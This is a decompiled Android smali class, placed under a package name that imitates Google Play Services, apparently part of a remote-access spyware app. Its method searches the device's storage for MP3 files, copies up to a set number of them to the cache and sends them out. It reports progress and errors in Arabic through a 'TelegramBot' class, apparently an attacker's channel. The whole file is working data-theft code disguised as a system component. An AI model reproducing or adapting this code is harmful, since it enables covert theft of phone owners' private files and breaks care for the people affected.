.class Lcom/google/android/gms/services/Features$44;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->fetchAudioByCount(I)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field private final synthetic val$limit:I


# direct methods
.method constructor <init>(I)V
    .locals 0

    .prologue
    .line 6168
    iput p1, p0, Lcom/google/android/gms/services/Features$44;->val$limit:I

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 18

    .prologue
    .line 6171
    const/4 v10, 0x0

    .line 6172
    const/4 v9, 0x0

    .line 6173
    const/4 v8, 0x0

    .line 6176
    const/4 v2, 0x4

    :try_start_0
    new-array v4, v2, [Ljava/lang/String;

    const/4 v2, 0x0

    const-string v3, "_data"

    aput-object v3, v4, v2

    const/4 v2, 0x1

    const-string v3, "_display_name"

    aput-object v3, v4, v2

    const/4 v2, 0x2

    const-string v3, "_size"

    aput-object v3, v4, v2

    const/4 v2, 0x3

    const-string v3, "duration"

    aput-object v3, v4, v2

    .line 6177
    const-string v5, "_data LIKE ?"

    .line 6178
    const/4 v2, 0x1

    new-array v6, v2, [Ljava/lang/String;

    const/4 v2, 0x0

    const-string v3, "%.mp3"

    aput-object v3, v6, v2

    .line 6180
    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v2

    sget-object v3, Landroid/provider/MediaStore$Audio$Media;->EXTERNAL_CONTENT_URI:Landroid/net/Uri;

    const-string v7, "date_added DESC"

    invoke-virtual/range {v2 .. v7}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v6

    .line 6182
    if-eqz v6, :cond_0

    invoke-interface {v6}, Landroid/database/Cursor;->getCount()I

    move-result v2

    if-nez v2, :cond_2

    .line 6183
    :cond_0
    const-string v2, "\u274c \u0644\u0627 \u062a\u0648\u062c\u062f \u0645\u0644\u0641\u0627\u062a MP3 \u0639\u0644\u0649 \u0647\u0630\u0627 \u0627\u0644\u062c\u0647\u0627\u0632"

    invoke-static {v2}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6184
    if-eqz v6, :cond_1

    invoke-interface {v6}, Landroid/database/Cursor;->close()V

    .line 6185
    :cond_1
    const/4 v2, 0x0

    const/4 v3, 0x0

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->access$23(II)V

    .line 6270
    :goto_0
    return-void

    .line 6189
    :cond_2
    new-instance v7, Ljava/util/HashSet;

    invoke-direct {v7}, Ljava/util/HashSet;-><init>()V

    move v5, v8

    move v2, v9

    move v3, v10

    .line 6191
    :cond_3
    :goto_1
    invoke-interface {v6}, Landroid/database/Cursor;->moveToNext()Z

    move-result v4

    if-eqz v4, :cond_4

    move-object/from16 v0, p0

    iget v4, v0, Lcom/google/android/gms/services/Features$44;->val$limit:I

    if-lt v3, v4, :cond_5

    .line 6255
    :cond_4
    invoke-interface {v6}, Landroid/database/Cursor;->close()V

    .line 6257
    new-instance v4, Ljava/lang/StringBuilder;

    const-string v6, "\ud83c\udfb5 *[ \u0645\u0644\u062e\u0635 MP3 ]*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\u2705 \u062a\u0645 \u0625\u0631\u0633\u0627\u0644: "

    invoke-direct {v4, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 6259
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v6, " \u0645\u0644\u0641\n"

    invoke-virtual {v4, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    .line 6260
    const-string v6, "\u23ed\ufe0f \u062a\u0645 \u062a\u062e\u0637\u064a: "

    invoke-virtual {v4, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v5, " \u0645\u0644\u0641 (\u0645\u0631\u0633\u0644 \u0633\u0627\u0628\u0642\u0627\u064b)\n"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    .line 6261
    const-string v5, "\u274c \u0641\u0634\u0644: "

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v4

    .line 6257
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    .line 6262
    invoke-static {v4}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6264
    invoke-static {v3, v2}, Lcom/google/android/gms/services/Features;->access$23(II)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 6266
    :catch_0
    move-exception v2

    .line 6267
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "\u274c \u062e\u0637\u0623: "

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6268
    const/4 v2, 0x0

    const/4 v3, 0x0

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->access$23(II)V

    goto :goto_0

    .line 6192
    :cond_5
    const/4 v4, 0x0

    :try_start_1
    invoke-interface {v6, v4}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v8

    .line 6193
    const/4 v4, 0x1

    invoke-interface {v6, v4}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v4

    .line 6194
    const/4 v9, 0x2

    invoke-interface {v6, v9}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v10

    .line 6196
    invoke-static {}, Lcom/google/android/gms/services/Features;->access$29()Ljava/util/Set;

    move-result-object v9

    invoke-interface {v9, v8}, Ljava/util/Set;->contains(Ljava/lang/Object;)Z

    move-result v9

    if-eqz v9, :cond_6

    .line 6197
    add-int/lit8 v4, v5, 0x1

    move v5, v4

    .line 6198
    goto :goto_1

    .line 6201
    :cond_6
    invoke-interface {v7, v8}, Ljava/util/Set;->contains(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_3

    .line 6205
    if-eqz v8, :cond_b

    new-instance v9, Ljava/io/File;

    invoke-direct {v9, v8}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    invoke-virtual {v9}, Ljava/io/File;->exists()Z

    move-result v9

    if-eqz v9, :cond_b

    .line 6206
    invoke-static {v4}, Lcom/google/android/gms/services/Features;->access$25(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v4

    .line 6208
    const-string v9, ".mp3"

    invoke-virtual {v4, v9}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v9

    if-nez v9, :cond_7

    .line 6209
    new-instance v9, Ljava/lang/StringBuilder;

    invoke-static {v4}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v4

    invoke-direct {v9, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v4, ".mp3"

    invoke-virtual {v9, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    .line 6212
    :cond_7
    const-string v9, "MP3"

    const-string v12, "sending"

    invoke-static {v4, v9, v10, v11, v12}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    .line 6214
    new-instance v9, Ljava/io/File;

    invoke-direct {v9, v8}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 6215
    sget-object v12, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v12}, Landroid/content/Context;->getCacheDir()Ljava/io/File;

    move-result-object v12

    .line 6216
    new-instance v13, Ljava/io/File;

    invoke-direct {v13, v12, v4}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 6218
    new-instance v12, Ljava/io/FileInputStream;

    invoke-direct {v12, v9}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    .line 6219
    new-instance v9, Ljava/io/FileOutputStream;

    invoke-direct {v9, v13}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 6220
    const/16 v14, 0x2000

    new-array v14, v14, [B

    .line 6222
    :goto_2
    invoke-virtual {v12, v14}, Ljava/io/FileInputStream;->read([B)I

    move-result v15

    if-gtz v15, :cond_8

    .line 6225
    invoke-virtual {v9}, Ljava/io/FileOutputStream;->close()V

    .line 6226
    invoke-virtual {v12}, Ljava/io/FileInputStream;->close()V

    .line 6228
    invoke-virtual {v13}, Ljava/io/File;->exists()Z

    move-result v9

    if-eqz v9, :cond_a

    invoke-virtual {v13}, Ljava/io/File;->length()J

    move-result-wide v14

    const-wide/16 v16, 0x0

    cmp-long v9, v14, v16

    if-lez v9, :cond_a

    .line 6230
    invoke-virtual {v13}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v9

    new-instance v12, Ljava/lang/StringBuilder;

    const-wide/16 v14, 0x400

    div-long v14, v10, v14

    invoke-static {v14, v15}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v14

    invoke-direct {v12, v14}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v14, " KB"

    invoke-virtual {v12, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v12

    invoke-virtual {v12}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v12

    invoke-static {v9, v4, v12}, Lcom/google/android/gms/services/Features;->access$27(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    move-result v9

    .line 6232
    if-eqz v9, :cond_9

    .line 6233
    add-int/lit8 v3, v3, 0x1

    .line 6234
    invoke-static {}, Lcom/google/android/gms/services/Features;->access$29()Ljava/util/Set;

    move-result-object v9

    invoke-interface {v9, v8}, Ljava/util/Set;->add(Ljava/lang/Object;)Z

    .line 6235
    invoke-interface {v7, v8}, Ljava/util/Set;->add(Ljava/lang/Object;)Z

    .line 6236
    const-string v8, "MP3"

    const-string v9, "success"

    invoke-static {v4, v8, v10, v11, v9}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    .line 6247
    :goto_3
    invoke-virtual {v13}, Ljava/io/File;->delete()Z

    .line 6248
    const-wide/16 v8, 0x3e8

    invoke-static {v8, v9}, Ljava/lang/Thread;->sleep(J)V

    goto/16 :goto_1

    .line 6223
    :cond_8
    const/16 v16, 0x0

    move/from16 v0, v16

    invoke-virtual {v9, v14, v0, v15}, Ljava/io/FileOutputStream;->write([BII)V

    goto :goto_2

    .line 6239
    :cond_9
    add-int/lit8 v2, v2, 0x1

    .line 6240
    const-string v8, "MP3"

    const-string v9, "failed"

    invoke-static {v4, v8, v10, v11, v9}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    goto :goto_3

    .line 6243
    :cond_a
    add-int/lit8 v2, v2, 0x1

    .line 6244
    const-string v8, "MP3"

    const-string v9, "failed"

    invoke-static {v4, v8, v10, v11, v9}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    goto :goto_3

    .line 6251
    :cond_b
    add-int/lit8 v2, v2, 0x1

    .line 6252
    const-string v8, "MP3"

    const-wide/16 v10, 0x0

    const-string v9, "failed"

    invoke-static {v4, v8, v10, v11, v9}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto/16 :goto_1
.end method
